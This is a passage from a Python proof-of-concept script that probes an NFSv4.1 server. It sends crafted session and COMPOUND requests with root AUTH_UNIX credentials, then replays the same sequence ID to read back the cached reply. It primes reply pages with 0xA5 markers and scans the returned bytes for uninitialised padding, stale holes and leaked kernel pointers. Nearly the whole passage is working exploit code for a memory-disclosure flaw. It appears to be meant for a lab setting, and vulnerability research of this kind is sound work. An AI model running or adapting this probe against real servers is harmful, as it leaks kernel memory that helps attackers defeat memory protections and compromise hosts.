    tag = spec["tag"]
    m = spec["expect"]
    A = align4(len(tag))
    sid = cl.create_session(spec["mrc"], 4, spec["mv"])
    cl.forms[name] = {"sid": sid}
    ops = [op_sequence(sid, 1, 1, 1)] + spec["tail"](ctx)
    body = compound(tag, ops, spec["mv"])
    cred = cred_unix(0, 0)

    if args.prime and m["pad_len"]:
        rep["prime"] = prime(cl, args, spec, m["pad_off"], m["pad_len"])
    r1 = cl.t.call(body, cred)
    rep["reply1_len"], rep["reply1_status"], rep["reply1_accept"] = (
        len(r1["full"]), r1["status"], r1["accept"])
    rep["reply1_hex"] = r1["full"][:min(len(r1["full"]), 208)].hex()
    _, ops1 = walk_ops(r1["body"])
    rep["reply1_ops"] = [(n, s) for n, s, _o in ops1]
    rep["reply1_len_matches_model"] = (len(r1["full"]) == m["reply_len"]
                                      or m["state"] == "sequence-ok")

    # pad-residue readout: bytes this request provably never wrote
    if m["pad_len"]:
        pad = r1["full"][m["pad_off"]:m["pad_off"] + m["pad_len"]]
        rep["pad"] = {"off": m["pad_off"], "bytes": pad.hex(),
                      "all_zero": pad == b"\x00" * len(pad)}

    # the cached blob lives at slot+0x47; read it back with the same seqid
    blob = None
    if m["store"]:
        r2 = cl.t.call(body, cred)
        rep["reply2_len"], rep["reply2_status"] = (len(r2["full"]),
                                                  r2["status"])
        rep["reply2_hex"] = r2["full"][:min(len(r2["full"]), 208)].hex()
        boff = BEFORE_SEQ + A
        if len(r2["full"]) >= boff:
            dl = m["dl"] if m["dl"] else (len(r2["full"]) - boff)
            blob = r2["full"][boff:boff + dl]
            rep["blob_len"] = len(blob)
            rep["blob"] = blob.hex()
            # what the store *should* have copied, from reply 1
            src = (r1["full"][m["data_offset"]:] if m["data_offset"]
                   else r1["full"][:m["dl"]])
            rep["blob_matches_reply1"] = (blob[:len(src)] == src[:len(blob)])
    if blob is None:
        blob = r1["full"][m["data_offset"] or 0:][:max(m["dl"], 64)]
        rep["blob_source"] = "reply1" if m["data_offset"] else "prefix"
    else:
        rep["blob_source"] = "replay"
    hits, susp = scan_blob(blob, near=args.near)
    rep["hits"] = hits
    rep["suspicious"] = susp
    stale = False
    if "hole" in spec and blob:
        hoff, hlen = spec["hole"](ctx)
        if hlen and hoff + hlen <= len(blob):
            hb = blob[hoff:hoff + hlen]
            stale = hb != b"\x00" * hlen
            hh, _ = scan_blob(hb, base_is_slot_data=False)
            rep["hole"] = {"off": hoff, "len": hlen, "bytes": hb.hex(),
                           "stale": stale,
                           "slot_off": SL_DATA + hoff,
                           "pointers_in_hole": [h["value"] for h in hh]}
    rep["verdict"] = ("POINTER" if hits else
                      ("STALE-HOLE" if stale else "no-pointer"))
    return rep


def prime(cl, args, spec_pad, pad_off, pad_len):
    """Send replies whose bytes at [pad_off, pad_off+pad_len) are 0xA5.., so the
    next tag-pad readout proves cross-request reply-page residue."""
    sid = cl.create_session(spec_pad["mrc"], 4, 1)
    tag = bytearray(args.prime_taglen)
    for i in range(len(tag)):
        if pad_off - OFF_TAG <= i < pad_off - OFF_TAG + pad_len:
            tag[i] = 0xA5
    hit = 0
    for _ in range(args.prime):
        cl.seq += 1
        _st, _body, full = cl.call([op_sequence(sid, cl.seq, 0, 0)],
                                   tag=bytes(tag))
        if len(full) >= pad_off + pad_len:
            if full[pad_off:pad_off + pad_len] == b"\xa5" * pad_len:
                hit += 1
    return {"sid": sid.hex(), "sent": args.prime, "marker": "a5" * pad_len,
            "hit": hit}


def exec_lab(args):
    cl = Client(args)
    report = {"target": "%s:%d" % (args.host, args.port), "forms": [],
              "started": time.strftime("%Y-%m-%dT%H:%M:%S")}
    try:
        cl.exchange_id()
        carrier = cl.create_session(MAXRESP_CACHED_DEFAULT, 4)
        report["clientid"] = "%#x" % cl.cid
        fh = None
        try:
            fh = cl.root_fh(carrier)
            report["export_fh"] = fh.hex() if fh else None
        except Abort as e:
            report["export_fh_error"] = str(e)
        sup = None
        if fh:
            try:
                sup = cl.supported_attrs(carrier, fh)
                report["supported_attrs"] = ["%#x" % w for w in sup]
            except Abort as e:
                report["supported_attrs_error"] = str(e)
        bmval = tuple(args.bmval) if args.bmval else (sup or (0x0000001E, 0, 0))
        ctx = {"fh": fh or b"\x00" * 8,
               "bmval": bmval,
               "xattr_name": args.xattr_name,
               "xattr_value": args.xattr_value,
               "xattr": False}
        if fh and args.forms in ("all", "getxattr", "listxattr"):
            try:
                ctx["xattr"] = cl.ensure_xattr(carrier, fh)
            except Abort as e:
                report["xattr_error"] = str(e)
        forms = build_forms(ctx)

        names = list(forms) if args.forms == "all" else args.forms.split(",")
        for name in names:
            if name not in forms:
                report["forms"].append({"form": name, "error": "unknown"})
                continue
            spec = forms[name]
            need = []
            for n in spec["needs"]:
                if n == "fh" and not fh:
                    need.append("export_fh")
                elif n == "xattr" and not ctx.get("xattr"):
                    need.append(args.xattr_name.decode())
            if need:
                report["forms"].append({"form": name,
                                        "error": "precondition missing",
                                        "missing": need})
                continue
            try:
                report["forms"].append(run_form(cl, name, spec, ctx, args))
            except Abort as e:
                report["forms"].append({"form": name, "error": str(e)})
            except OSError as e:
                report["forms"].append({"form": name, "error": "socket: %s" % e})
                break

        if args.destroy:
            try:
                for name, d in cl.forms.items():
                    cl.t.call(compound(b"", [op_destroy_session(d["sid"])], 1))
            except (Abort, OSError) as e:
                report["destroy_error"] = str(e)
    finally:
        cl.t.close()
        report["rpcs"] = cl.t.rpc
    return report


def print_report(rep):
    print("target %s  rpcs=%s" % (rep.get("target"), rep.get("rpcs")))
    for k in ("clientid", "export_fh", "supported_attrs", "prime",
              "prime_error", "export_fh_error"):
        if k in rep:
            print("  %-18s %s" % (k, rep[k]))
    for f in rep["forms"]:
        print("-" * 78)
        if "error" in f:
            print("%-9s ERROR %s %s" % (f["form"], f["error"],
                                        f.get("missing", "")))
            continue
        m = f["model"]
        print("%-9s mv=%d mrc=%d T=%d state=%s dl=%s"
              % (f["form"], f["mv"], f["maxresp_cached"], f["taglen"],
                 m["state"], m["dl"]))
        if "reply1_status" in f:
            print("  reply1: %d B status=%s ops=%s len_ok=%s"
                  % (f["reply1_len"], f["reply1_status"], f["reply1_ops"],
                     f["reply1_len_matches_model"]))
        if "prime" in f:
            print("  prime: %s" % (f["prime"],))
        if "pad" in f:
            print("  pad[%d]=%s all_zero=%s" % (f["pad"]["off"], f["pad"]["bytes"],
                                                f["pad"]["all_zero"]))
        if "reply2_status" in f:
            print("  reply2: %d B status=%s blob=%s B from %s (==reply1: %s)"
                  % (f["reply2_len"], f["reply2_status"], f.get("blob_len"),
                     f.get("blob_source"), f.get("blob_matches_reply1")))
        print("  blob:", (f.get("blob") or "")[:160])
        if "hole" in f: print("  hole:", f["hole"])
        print("  verdict:", f["verdict"])
        for h in f["hits"][:12]:
            print("    HIT off=%#05x %#018x %-16s %s"
                  % (h["off"], h["value"], h["class"], h["slot_field"]))
        for s in f["suspicious"][:6]:
            print("    ?   off=%#05x %#018x %s" % (s["off"], s["value"],
                                                   s["why"]))


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--host", default=os.environ.get("HOST", "127.0.0.1"))
    ap.add_argument("--port", type=int, default=int(os.environ.get("PORT", 2049)))
    ap.add_argument("--timeout", type=float, default=25.0)
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--exec", action="store_true", dest="exec_lab")
    ap.add_argument("--forms", default="all",
                    help="all or comma list: min,max,pad,bound,getfh,getattr,"
                         "readdir,getxattr,listxattr")
    ap.add_argument("--prime", type=int, default=0,
                    help="prime the reply page N times before reading the pad")
    ap.add_argument("--prime-taglen", type=int, default=100)
    ap.add_argument("--export", default="shared",
                    help="path below the pseudoroot (LOOKUP chain)")
    ap.add_argument("--xattr-name", type=lambda s: s.encode(), default=None)
    ap.add_argument("--xattr-value", type=lambda s: s.encode(),
                    default=b"tf5xy",
                    help="5 B -> 3 unwritten pad bytes in the GETXATTR reply")
    ap.add_argument("--bmval", nargs=3, type=lambda s: int(s, 0), default=None)
    ap.add_argument("--destroy", action="store_true",
                    help="DESTROY_SESSION our sessions on the way out")
    ap.add_argument("--near", action="store_true",
                    help="also list 0xffff-prefixed near-miss words (noisy)")
    ap.add_argument("--json", default=None)
    args = ap.parse_args(argv)
    if args.xattr_name is None:
        args.xattr_name = b"user.tf5mark"

    if args.selftest:
        return 0 if selftest() else 1
    if args.dry_run:
        return dry_run(args)
    if not args.exec_lab:
        ap.print_help()
        print("\n(no --selftest/--dry-run/--exec given: nothing done)")
        return 2
    rep = exec_lab(args)
    print_report(rep)
    if args.json:
        with open(args.json, "w") as fh_:
            json.dump(rep, fh_, indent=1, default=str)
        print("json -> %s" % args.json)
    return 0


if __name__ == "__main__":
    sys.exit(main())
